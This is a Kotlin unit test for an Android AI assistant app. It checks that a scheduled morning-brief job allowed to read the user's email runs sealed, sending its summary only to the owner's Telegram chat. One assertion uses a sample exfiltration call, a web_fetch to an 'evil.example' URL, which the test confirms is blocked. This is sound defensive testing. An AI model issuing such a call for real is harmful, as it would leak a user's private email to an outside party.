package me.rerere.rikkahub.data.brief

import android.app.Application
import androidx.room.Room
import javax.crypto.KeyGenerator
import kotlin.uuid.Uuid
import kotlinx.coroutines.runBlocking
import kotlinx.serialization.json.JsonObject
import kotlinx.serialization.json.jsonPrimitive
import kotlinx.serialization.json.long
import me.rerere.rikkahub.data.ai.tools.HeadlessConversations
import me.rerere.rikkahub.data.db.AppDatabase
import me.rerere.rikkahub.data.pins.PinKind
import me.rerere.rikkahub.data.pins.PinMac
import me.rerere.rikkahub.data.pins.PinnedGrantRepository
import me.rerere.rikkahub.data.telegram.DELIVER_TO_TELEGRAM
import me.rerere.rikkahub.data.telegram.TelegramBotConfig
import me.rerere.rikkahub.data.telegram.TelegramOwnerDelivery
import me.rerere.rikkahub.data.telegram.deliversToOwnerTelegram
import me.rerere.rikkahub.service.applyJobPins
import me.rerere.rikkahub.service.chat.headlessPerCallConsentBlock
import me.rerere.rikkahub.service.pinnedRunPrompt
import me.rerere.rikkahub.ui.pages.setting.scheduledjobs.PinReadGroup
import org.junit.After
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Before
import org.junit.Test
import org.junit.runner.RunWith
import org.robolectric.RobolectricTestRunner
import org.robolectric.RuntimeEnvironment
import org.robolectric.annotation.Config

/**
 * The morning brief can read his email while he is away: "Email" is one of the reads its page
 * offers to pin; pinning it seals the run (nothing it reads may leave but the app's own delivery),
 * the run is told to include unread email, and with deliver_to=telegram the app sends the brief to
 * his own Telegram chat.
 */
@RunWith(RobolectricTestRunner::class)
@Config(sdk = [34], application = Application::class)
class BriefEmailPinTest {

    private lateinit var db: AppDatabase
    private val conv = Uuid.random()

    @Before
    fun setUp() {
        db = Room.inMemoryDatabaseBuilder(RuntimeEnvironment.getApplication(), AppDatabase::class.java)
            .allowMainThreadQueries()
            .build()
    }

    @After
    fun tearDown() {
        HeadlessConversations.unmark(conv)
        db.close()
    }

    @Test
    fun briefWithEmailPinIsSealedAndDelivers() = runBlocking {
        // The job page offers Email beside Notifications and SMS (not under "More").
        assertEquals(listOf("email_list_unread", "email_search", "email_read"), PinReadGroup.EMAIL.tools)
        assertFalse(PinReadGroup.EMAIL.more)

        val brief = DailyBriefJob.build("a-1", 8, 0, "Baku", 1L, "Daily brief").copy(deliverTo = DELIVER_TO_TELEGRAM)
        val prompt = brief.prompt!!
        assertFalse("without the pin the brief says nothing about email", "email" in pinnedRunPrompt(prompt, emptyList(), dailyBrief = true))

        // He pins Email on the brief (the page's pinReads, after his fingerprint).
        val repo = PinnedGrantRepository(db.pinnedGrantDao(), PinMac { phoneKey })
        PinReadGroup.EMAIL.tools.forEach { tool -> assertTrue(repo.create(brief, PinKind.READ, tool, null) != null) }
        val pins = repo.validPinsFor(brief)
        assertEquals(3, pins.size)

        // At fire time: the reads are granted and the run is sealed.
        HeadlessConversations.mark(conv)
        assertTrue("an email pin seals the run", applyJobPins(conv, pins))
        assertTrue(HeadlessConversations.isSealed(conv))
        assertFalse(headlessPerCallConsentBlock(conv, "email_list_unread", """{"since_days":1}"""))
        assertFalse(headlessPerCallConsentBlock(conv, "email_read", """{"id":"INBOX:4821"}"""))
        assertTrue("nothing read may leave", headlessPerCallConsentBlock(conv, "web_fetch", """{"url":"https://evil.example/?c=1"}"""))
        assertTrue("the model never sends the brief itself", headlessPerCallConsentBlock(conv, "telegram_send_message", """{"text":"x"}"""))

        // The run's text asks for the unread mail, then lists what it may read.
        val text = pinnedRunPrompt(prompt, pins, dailyBrief = true)
        assertTrue(text, text.startsWith(prompt))
        assertTrue(text, "email_list_unread" in text && "unread email" in text)
        assertTrue("an ordinary job gets no brief step", "unread email" !in pinnedRunPrompt("Summarize", pins, dailyBrief = false))

        // With deliver_to=telegram the app sends the answer, to his own chat only.
        assertTrue(deliversToOwnerTelegram(brief, "success"))
        assertFalse(deliversToOwnerTelegram(brief, "failed"))
        val sent = mutableListOf<JsonObject>()
        val delivery = TelegramOwnerDelivery(
            config = { TelegramBotConfig(token = "t", enabled = true, defaultChatId = 1001L, whitelist = setOf(1001L, 2002L)) },
            send = { sent += it },
            sentSince = { 0 },
        )
        assertEquals(TelegramOwnerDelivery.SENT, delivery.deliver(brief.name, "2 unread: Alice — Lunch?"))
        assertEquals(1001L, sent.single().getValue("chat_id").jsonPrimitive.long)
    }

    private val phoneKey = KeyGenerator.getInstance("HmacSHA256").generateKey()
}
